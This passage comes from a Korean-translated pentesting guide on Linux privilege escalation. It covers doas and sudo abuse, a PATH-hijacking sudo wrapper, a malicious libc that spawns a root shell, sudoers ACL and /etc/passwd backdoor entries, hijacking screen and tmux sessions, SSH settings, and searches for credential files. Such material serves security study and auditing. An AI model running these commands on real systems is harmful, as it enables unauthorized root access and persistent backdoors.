echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

OpenBSD용 `doas`처럼 `sudo` 바이너리의 대안도 있습니다. `/etc/doas.conf`의 설정을 확인하세요.

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

`doas`에서 편집기나 인터프리터를 사용할 수 있다면 GTFOBins 스타일의 탈출 방법을 확인하세요.

```bash
doas vim
:!/bin/sh
```

원래 Python 기반인 `dstat`에 대한 루트 권한의 `doas` 규칙도 플러그인 경로를 검토할 만합니다. 해당 [매뉴얼](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1)과 [소스 코드](https://github.com/dstat-real/dstat/blob/master/dstat)에는 `dstat_*.py` 플러그인이 있는 위치로 `/usr/share/dstat/` 및 `/usr/local/share/dstat/`가 나열되어 있습니다. 현재 사용자가 설치된 빌드에서 실제로 사용되는 위치에 쓰기 및 검색 권한이 있다면, 선택한 플러그인이 `doas`의 RunAs ID로 실행될 수 있습니다. 유효한 규칙, 해당 빌드의 플러그인 검색 방식, 디렉터리 및 상위 디렉터리의 권한 또는 ACL, 호출자가 플러그인을 선택할 수 있는지 확인하세요. `dstat` 규칙이나 쓰기 가능한 디렉터리만으로는 단서일 뿐입니다. 다른 `dstat` 구현에서는 플러그인 시스템이 다를 수 있습니다. 플러그인을 로드하지 말고 메타데이터를 수동적으로 검사하세요.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo 하이재킹

**사용자가 보통 머신에 접속해 `sudo`를 사용한다**는 것을 알고 있고, 해당 사용자 컨텍스트에서 셸을 얻었다면, **새 sudo 실행 파일을 만들어** 코드를 루트 권한으로 실행한 다음 사용자의 명령을 실행할 수 있습니다. 그런 다음 사용자 컨텍스트의 **$PATH를 수정**하세요(예를 들어 .bash_profile에 새 경로를 추가). 그러면 사용자가 sudo를 실행할 때 사용자의 sudo 실행 파일이 실행됩니다.

사용자가 bash가 아닌 다른 셸을 사용한다면 새 경로를 추가하기 위해 다른 파일을 수정해야 합니다. 예를 들어 [sudo-piggyback](https://github.com/APTy/sudo-piggyback)는 `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`을 수정합니다. 다른 예시는 [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)에서 확인할 수 있습니다.

또는 다음과 비슷한 명령을 실행할 수 있습니다:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>공유 라이브러리

### ld.so

`/etc/ld.so.conf` 파일은 **로드된 구성 파일이 어디에 있는지** 나타냅니다. 일반적으로 이 파일에는 다음 경로가 포함되어 있습니다. `include /etc/ld.so.conf.d/*.conf`

즉, `/etc/ld.so.conf.d/*.conf`의 구성 파일을 읽습니다. 이 구성 파일은 **다른 폴더를 가리키며** , **라이브러리**를 **검색**할 수 있습니다. 예를 들어 `/etc/ld.so.conf.d/libc.conf`의 내용은 `/usr/local/lib`입니다. **즉, 시스템이 `/usr/local/lib`에서 라이브러리를 검색합니다**.

어떤 이유로든 **사용자에게** 다음 경로 중 하나에 쓰기 권한이 있다면, 즉 `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, `/etc/ld.so.conf.d/` 내부의 파일, 또는 `/etc/ld.so.conf.d/*.conf`에 지정된 구성 파일 내의 폴더에 쓰기 권한이 있다면, 권한을 상승시킬 수 있습니다.\
다음 페이지에서 **이 잘못된 구성을 악용하는 방법**을 살펴보세요:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

라이브러리를 `/var/tmp/flag15/`에 복사하면 `RPATH` 변수에 지정된 대로 프로그램이 해당 위치의 라이브러리를 사용합니다.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

그런 다음 `/var/tmp`에 악성 라이브러리를 만들고 `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`를 사용하세요.

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>기능

Linux 기능은 프로세스에 사용 가능한 루트 권한의 **일부를 제공합니다**. 이를 통해 root **권한을 더 작고 서로 구분되는 단위로 나눕니다**. 그런 다음 각 단위를 프로세스에 독립적으로 부여할 수 있습니다. 이렇게 하면 전체 권한 집합이 줄어들어 악용 위험이 낮아집니다.\
다음 페이지에서 **기능과 이를 악용하는 방법에 대해 자세히 알아보세요**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>디렉터리 권한

디렉터리에서 **"실행" 비트**는 해당 사용자가 폴더로 "**cd**"할 수 있음을 의미합니다.\
**"읽기"** 비트는 사용자가 **파일**을 **나열**할 수 있음을 의미하며, **"쓰기"** 비트는 사용자가 새 **파일**을 **삭제**하고 **만들** 수 있음을 의미합니다.

## <span class="translation-source-anchor" id="acls"></span>ACL

액세스 제어 목록(ACL)은 재량적 권한의 두 번째 계층으로, **기존 ugo/rwx 권한을 재정의할 수 있습니다**. 이러한 권한은 소유자가 아니거나 그룹에 속하지 않은 특정 사용자에게 권한을 허용하거나 거부하여 파일 또는 디렉터리 액세스를 더 세밀하게 제어할 수 있게 합니다. 이러한 **세분성 덕분에 액세스를 더욱 정밀하게 관리할 수 있습니다**. 자세한 내용은 [**여기**](https://linuxconfig.org/how-to-manage-acls-on-linux)에서 확인할 수 있습니다.<sup>[[19]](#references)</sup>

사용자 "kali"에게 파일에 대한 읽기 및 쓰기 권한을 **부여** :

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

시스템에서 특정 ACL이 설정된 파일을 **가져오기** :

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>sudoers 추가 설정 파일에 숨겨진 ACL 백도어

흔히 발생하는 잘못된 설정은 `/etc/sudoers.d/`의 root 소유 파일이 `440` 모드인데도 ACL을 통해 권한이 낮은 사용자에게 쓰기 액세스를 허용하는 것입니다.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

`user:alice:rw-`와 같은 항목이 보이면, 제한적인 모드 비트에도 불구하고 해당 사용자는 sudo 규칙을 추가할 수 있습니다:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

이는 놓치기 쉬운 고위험 ACL 지속성/권한 상승 경로입니다. 특히 `ls -l`만으로 검토할 때 간과하기 쉽습니다.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>열린 셸 세션

사용자 간 GNU Screen 액세스는 버전만으로 결정되는 것이 아니라 **실행 중인 세션의 설정과 ACL**에 따라 달라집니다. [GNU Screen 문서](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html)에 따르면 다중 사용자 지원을 포함해 빌드해야 합니다. `multiuser on`과 `acladd` 또는 적절한 `aclchg` 권한 부여가 있으면 다른 사용자가 세션에 연결할 수 있습니다. 사용자 간 세션 조회를 위해서는 [매뉴얼에서 setuid-root도 요구합니다](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html). root 소유의 소켓이 보이거나 SUID `screen` 바이너리가 있다는 사실만으로는 연결 가능한 root 셸이 있음을 입증할 수 없습니다. 권한 상승으로 간주하기 전에 실제 세션이 다중 사용자 모드인지, 현재 사용자에게 입력 및 명령 실행 권한이 유효하게 부여되었는지, 해당 세션의 셸이 권한 있는 소유자 계정으로 실행되는지 확인하세요.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>screen 세션 가로채기

**screen 세션 나열**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![screen 세션 가로채기 - 소켓 위치(일부 시스템에서는 한쪽이 다른 쪽의 심볼릭 링크로 노출됨): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**세션에 연결**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>tmux 세션 가로채기

이는 **구버전 tmux의 문제**였습니다. 비특권 사용자로는 root가 만든 tmux(v2.1) 세션을 가로챌 수 없었습니다.

**tmux 세션 나열**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![소켓 위치(일부 시스템에서는 한쪽이 다른 쪽의 심볼릭 링크로 노출됨) - tmux 세션 가로채기: tmux -S /tmp/dev sess ls 해당 소켓을 사용해 나열합니다. 해당 소켓에서 tmux 세션을 시작할 수 있습니다...](<../../images/image (837).png>)

**세션에 연결**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

예시는 **HTB의 Valentine 박스**를 확인하세요.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Debian OpenSSL 예측 가능한 PRNG - CVE-2008-0166

취약했던 과거 기간에 영향을 받은 Debian 또는 파생 배포판의 OpenSSL 빌드로 생성된 키는 무작위성이 예측 가능할 수 있습니다. 현재 호스트의 배포판이나 패치된 OpenSSL 버전만으로는 과거 키의 생성 방식을 알 수 없습니다. 적절한 과거 블랙리스트와 출처 정보를 통해 **해당 키**를 확인하세요. Debian의 [`ssh-vulnkey` 설명서](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html)에는 공개 키와 `authorized_keys`를 검사하는 방법이 나와 있으며, [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1)에는 OpenSSL 수정 사항이 기록되어 있습니다. 특권 계정의 `authorized_keys`에 항목이 있다고 해서 곧바로 권한 상승이 가능한 것은 아닙니다. 이에 해당하는 개인 키를 복구할 수 있고, 유효한 SSH 정책이 해당 계정에 그 키를 여전히 허용하는 경우에만 권한 상승의 단서가 됩니다. 취약한 **호스트** 키 자체는 로그인 자격 증명이 아닙니다. 침해된 키를 교체하고 기존 키 승인 항목을 삭제하세요.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>SSH의 주요 설정 값

- **PasswordAuthentication:** 비밀번호 인증을 허용할지 지정합니다. OpenSSH의 기본값은 `yes`이지만, 배포판의 설정으로 이를 덮어쓸 수 있습니다.
- **PubkeyAuthentication:** 공개 키 인증을 허용할지 지정합니다. 기본값은 `yes`입니다.
- **PermitEmptyPasswords**: 비밀번호 인증이 허용된 경우, 빈 비밀번호 문자열을 사용하는 계정의 로그인을 서버가 허용할지 지정합니다. 기본값은 `no`입니다.

### <span class="translation-source-anchor" id="login-control-files"></span>로그인 제어 파일

이 파일들은 로그인 가능한 사용자와 로그인 방식을 제어합니다:

- **`/etc/nologin`**: 이 파일이 있으면 root가 아닌 사용자의 로그인을 차단하고 파일의 메시지를 출력합니다.
- **`/etc/securetty`**: root 로그인 위치(TTY 허용 목록)를 제한합니다.
- **`/etc/motd`**: 로그인 후 표시되는 배너(환경 또는 유지보수 세부 정보가 노출될 수 있음).

### <span class="translation-source-anchor" id="permitrootlogin"></span>루트 로그인 허용

root가 ssh를 사용해 로그인할 수 있는지 지정합니다. OpenSSH 업스트림 기본값은 `prohibit-password`이며, 배포판 설정에서 이를 재정의할 수 있습니다. 가능한 값:

- `yes`: root는 비밀번호와 개인 키를 사용해 로그인할 수 있습니다.
- `without-password` 또는 `prohibit-password`: root는 개인 키로만 로그인할 수 있습니다.
- `forced-commands-only`: root는 개인 키를 사용하고 commands 옵션이 지정된 경우에만 로그인할 수 있습니다.
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>신뢰할 수 있는 SSH 사용자 인증서 인증 기관

`TrustedUserCAKeys`는 sshd가 **사용자** 인증서에 서명하는 데 신뢰하는 공개 키를 지정합니다. 해당 개인 CA 키를 낮은 권한의 사용자가 읽을 수 있다면, 누가 인증서를 발급받을 수 있는지와 어떤 계정 주체로 인증될 수 있는지 검토하세요. `AuthorizedPrincipalsFile` 또는 `AuthorizedPrincipalsCommand`로 허용되는 이름을 제한할 수 있습니다. 둘 다 설정되지 않은 경우 인증서에는 대상 계정 이름이 포함되어야 합니다. `PermitRootLogin prohibit-password`는 root의 비밀번호 인증을 차단하지만 인증서 인증은 여전히 허용할 수 있습니다. 키 경로가 노출된 것만으로는 접근이 가능하다고 입증되지 않습니다. 공개 키와 개인 키 쌍, 실제 적용되는 `Match` 규칙, 계정 정책, 키 암호, 폐기 여부 및 허용되는 서명 알고리즘을 확인하세요. 열거 결과에 개인 키 바이트를 포함하지 마세요. [OpenSSH 서버 구성 매뉴얼](https://man.openbsd.org/sshd_config#TrustedUserCAKeys)을 참조하세요.

권한 위임 규칙에 따라 사용자가 키 소유자의 계정 권한으로 제한 없는 [인증서 서명자(예: `ssh-keygen -s`)](https://man.openbsd.org/ssh-keygen#-s)를 실행할 수 있다면, 현재 사용자가 개인 CA 키를 **읽을 수 없어도** 해당 키를 사용할 수 있습니다. 허용된 명령과 인수를 정확히 확인하고, 서명자 계정이 키에 접근할 수 있는지, 실제 sshd 구성에서 신뢰하는 공개 CA인지, 대상 계정에서 허용되는 주체인지, 인증서의 유효 기간 및 해당 계정의 로그인 정책을 함께 대조하세요. 위임된 서명자 명령이나 신뢰할 수 있는 CA 파일만으로는 다른 계정에 접근할 수 있다고 입증되지 않습니다. 수동 열거 중에는 테스트 인증서에 서명하지 마세요.

계정별 별도 CA 신뢰 경로는 [SSH 인증서 주체 구분자 혼동](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion)을 참조하세요.

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>인증된 키 파일

사용자 인증에 사용할 수 있는 공개 키가 포함된 파일을 지정합니다. 홈 디렉터리로 대체되는 `%h` 같은 토큰을 포함할 수 있습니다. **절대 경로를 지정할 수 있으며** (`/`로 시작), **사용자 홈 디렉터리를 기준으로 한 상대 경로**도 지정할 수 있습니다. 예:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

이 설정에서는 "**testusername**" 사용자의 **개인** 키로 로그인을 시도하면 ssh가 해당 키의 공개 키를 `/home/testusername/.ssh/authorized_keys` 및 `/home/testusername/access`에 있는 키와 비교합니다.

### ForwardAgent/AllowAgentForwarding

SSH 에이전트 포워딩을 사용하면 서버에 키를 두고 가지 않고도(x2/>) **로컬 SSH 키를 사용할 수 있습니다** (암호가 설정되지 않은 키!). 따라서 ssh를 통해 **호스트로** **이동한** 뒤, 그곳에서 다른 호스트로 **다시 이동할 수 있습니다** **처음 접속한 호스트에** 있는 **키를** **사용하여**.

이 옵션을 `$HOME/.ssh.config`에 다음과 같이 설정해야 합니다:

```
Host example.com
  ForwardAgent yes
```

사용자가 다른 컴퓨터로 이동할 때마다 `Host`가 `*`로 설정되어 있으면 해당 호스트가 키에 액세스할 수 있다는 점에 유의하세요(보안 문제가 됩니다).

`/etc/ssh_config` 파일은 이 **옵션**을 **재정의**하여 이 구성을 허용하거나 거부할 수 있습니다.\
`/etc/sshd_config` 파일에서 `AllowAgentForwarding` 키워드를 사용해 ssh-agent 전달을 **허용**하거나 **거부**할 수 있습니다(기본값은 허용).

환경에 에이전트 전달이 구성되어 있는 것을 발견했다면 다음 페이지를 읽어 보세요. **이를 악용해 권한을 상승시킬 수 있습니다**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>흥미로운 파일

### <span class="translation-source-anchor" id="profiles-files"></span>프로필 파일

`/etc/profile` 파일과 `/etc/profile.d/` 아래의 파일은 **사용자가 새 셸을 실행할 때 실행되는 스크립트**입니다. 따라서 이들 파일 중 하나라도 **작성하거나 수정할 수 있다면 권한을 상승시킬 수 있습니다**.

```bash
ls -l /etc/profile /etc/profile.d/
```

이상한 프로필 스크립트가 발견되면 **민감한 정보**가 있는지 확인해야 합니다.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Passwd/Shadow 파일

운영체제에 따라 `/etc/passwd` 및 `/etc/shadow` 파일의 이름이 다르거나 백업 파일이 있을 수 있습니다. 따라서 파일을 모두 **찾은 뒤** 내부에 **해시가 있는지** 확인할 수 있도록 해당 파일을 **읽을 수 있는지 확인하는 것이 좋습니다** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

경우에 따라 `/etc/passwd`(또는 이에 해당하는) 파일에서 **비밀번호 해시**를 찾을 수 있습니다.

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>쓰기 가능한 /etc/passwd

먼저 다음 명령 중 하나를 사용해 비밀번호를 생성합니다.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

그런 다음 `hacker` 사용자를 추가하고 생성한 비밀번호를 설정합니다.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

예: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

이제 `hacker:hacker`를 사용해 `su` 명령을 실행할 수 있습니다.

또는 다음 줄을 사용해 비밀번호가 없는 더미 사용자를 추가할 수 있습니다.\
경고: 현재 시스템의 보안이 저하될 수 있습니다.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

참고: BSD 플랫폼에서는 `/etc/passwd`가 `/etc/pwd.db` 및 `/etc/master.passwd`에 있으며, `/etc/shadow`의 이름은 `/etc/spwd.db`로 변경되어 있습니다.

일부 **민감한 파일에 쓸 수 있는지** 확인해야 합니다. 예를 들어, 일부 **서비스 구성 파일**에 쓸 수 있나요?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

예를 들어 시스템에서 **tomcat** 서버를 실행 중이고 **/etc/systemd/ 안에 있는 Tomcat 서비스 구성 파일을 수정할 수 있다면,** 다음 줄을 수정할 수 있습니다:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

다음에 tomcat이 시작될 때 백도어가 실행됩니다.

### <span class="translation-source-anchor" id="check-folders"></span>폴더 확인

다음 폴더에 백업이나 흥미로운 정보가 있을 수 있습니다: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (마지막 폴더는 읽을 수 없을 가능성이 높지만 시도해 보세요).

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>이상한 위치/소유 파일

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>최근 몇 분 동안 수정된 파일

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>SQLite DB 파일

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

읽을 수 있는 애플리케이션 데이터베이스에서는 사용자 이름과 비밀번호 해시가 있는지 테이블 및 열 이름을 확인하세요. 해시를 찾는 것, 해당 비밀번호를 복구하는 것, 그리고 로컬 계정에서 재사용되는지 입증하는 것은 각각 별개의 단계입니다. 일반적인 32자리 16진수 문자열만으로는 MD5 해시나 계정 접근 권한이 있다고 추론하기에 충분하지 않습니다.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml 파일

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

읽을 수 있는 셸 기록에 `sudo` 명령 뒤로 짧고 비밀번호처럼 보이는 줄이 있다면, 주변 줄을 직접 살펴보세요. 일반적인 `sudo` 프롬프트에 입력한 비밀번호는 셸 기록에 저장되지 않습니다. 그 뒤에 나오는 줄은 실수로 셸에 입력했을 가능성일 뿐, 유효한 비밀번호라는 증거는 아닙니다. `.sudo_as_admin_successful` 표시는 과거 사용 기록일 뿐, 현재 권한을 나타내지는 않습니다.

### <span class="translation-source-anchor" id="hidden-files"></span>숨김 파일

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**PATH에 있는 스크립트/바이너리**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**웹 파일**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**백업**

백업 디렉터리 안의 읽을 수 있는 파일뿐 아니라 **이름**에 `backup`이 포함된 파일도 살펴보세요. 이름이 불분명하거나 암호화된 확장자를 가진 아카이브에도 오래된 애플리케이션 데이터가 들어 있을 수 있습니다. 암호화된 아카이브는 노출 가능성이 있는 대상일 뿐입니다. 비밀번호 복구, 내용 확인, 애플리케이션 해시 복구, 그리고 해당 비밀번호가 Unix 계정에서 재사용되는지 확인하는 것은 검증해야 할 별개의 단계입니다. 아카이브에 해시가 있다고 해서 로컬 로그인이 가능하다는 뜻은 아닙니다.

읽을 수 있는 가상 머신 백업도 같은 방식으로 검토해야 합니다. VirtualBox `.vbox` 구성 파일은 연결된 `.vdi` 이미지를 식별하고 암호화된 디스크 키 메타데이터를 포함할 수 있습니다. [VirtualBox 문서에 따르면 암호화된 데이터 키는 VM 구성에 저장됩니다](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). 오프라인 디스크 검토를 하려면 구성 파일과 이미지 모두에 접근할 수 있어야 합니다. 게스트 볼륨에는 별도의 키가 필요한 [LUKS 암호화 계층](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc)이 있을 수 있습니다. 승인된 방식으로 복호화한 뒤에도 오래된 스크립트나 구성 파일에 비밀번호가 들어 있을 수 있습니다. 이를 로컬 권한 상승으로 판단하려면 해당 자격 증명이 호스트 계정에서 현재도 유효한지, 그리고 유효한 `sudo` 정책으로 권한이 필요한 명령을 실행할 수 있는지 확인해야 합니다. 수동 열거 중에는 이미지를 복사하거나 복호화하거나 마운트하지 말고 경로와 권한만 조사하세요.

읽을 수 있는 아카이브를 검사할 때는 먼저 압축을 풀지 말고 구성원 파일 이름을 나열하세요. 숨겨진 인증 파일, 복구 코드 자료, SSH 키가 있을 수 있으며, 활성 시스템에 있는 사본은 보호되어 있을 수도 있습니다. 파일 이름은 단서일 뿐이므로, 실제 자료와 계정에서의 재사용 여부를 각각 확인하세요.

백업 디렉터리에서 **다른 사용자가 소유한 읽을 수 있는 아카이브**를 우선적으로 확인하세요. 특히 root 소유 아카이브와 그룹 멤버십을 통해 접근할 수 있는 아카이브를 살펴보세요. 오래된 아카이브에는 활성 시스템의 사본이 보호되어 있더라도 구성 정보나 인증 비밀 정보가 들어 있을 수 있습니다. [Backrest](https://garethgeorge.github.io/backrest/)와 같은 로컬 백업 UI의 경우, 서비스가 실제로 사용하는 계정과 권한이 낮은 사용자가 해당 구성 파일을 읽거나 UI에 인증할 수 있는지 확인하세요. 해당 [후크](https://garethgeorge.github.io/backrest/docs/hooks)와 [restic 명령 인터페이스](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto)는 데몬의 파일 및 명령 권한으로 작동할 수 있습니다. 루프백 리스너만으로는 영향 범위를 판단할 수 없습니다. Backrest의 `passwordBcrypt`는 일반 텍스트 비밀번호가 아니라 [인증 코드](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go)에 있는 base64 인코딩 bcrypt 해시입니다. 노출된 아카이브나 UI를 권한 경계로 간주하기 전에 서비스의 신원, 사용할 수 있는 자격 증명, 관련 플랜 또는 저장소에 대한 접근 권한을 확인하세요.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>비밀번호가 포함된 것으로 알려진 파일

[**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)의 코드를 살펴보면 비밀번호가 들어 있을 수 있는 **여러 파일을 검색합니다**.\
이를 위해 사용할 수 있는 **또 다른 유용한 도구**는 [**LaZagne**](https://github.com/AlessandroZ/LaZagne)입니다. Windows, Linux 및 Mac의 로컬 컴퓨터에 저장된 다양한 비밀번호를 검색하는 데 사용하는 오픈 소스 애플리케이션입니다.

`/etc/guacamole/guacamole.properties`를 읽을 수 있다면 `mysql-*`, `postgresql-*` 또는 `sqlserver-*` 데이터베이스 연결 설정을 검토하세요. 계정에 Guacamole JDBC 테이블을 읽을 권한이 있는 경우 `guacamole_connection_parameter`에 저장된 SSH `username`, `password`, `private-key` 또는 `passphrase` 값이 포함되어 있을 수 있습니다. 연결 ID와 매개변수 이름부터 확인한 다음 관련 행만 살펴보세요. 저장된 값은 재사용 가능한 비밀 정보가 아니라 동적 토큰이나 볼트 참조일 수 있습니다. [Guacamole JDBC 스키마](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) 및 [SSH 연결 매개변수](https://guacamole.apache.org/doc/gug/configuring-guacamole.html)를 참조하세요.

[pswm 비밀번호 관리자](https://github.com/Julynx/pswm#usage)는 기본적으로 `~/.local/share/pswm/pswm`에 암호화된 볼트를 저장합니다. 다른 사용자의 볼트가 보인다면 소유권과 현재 계정으로 실제 읽기가 가능한지 확인하세요. 볼트 경로만으로는 자격 증명을 알 수 없습니다. 마스터 비밀번호 복구, 재사용 가능한 계정 비밀번호 확인, 해당 계정의 권한 확인은 각각 별개의 단계입니다.

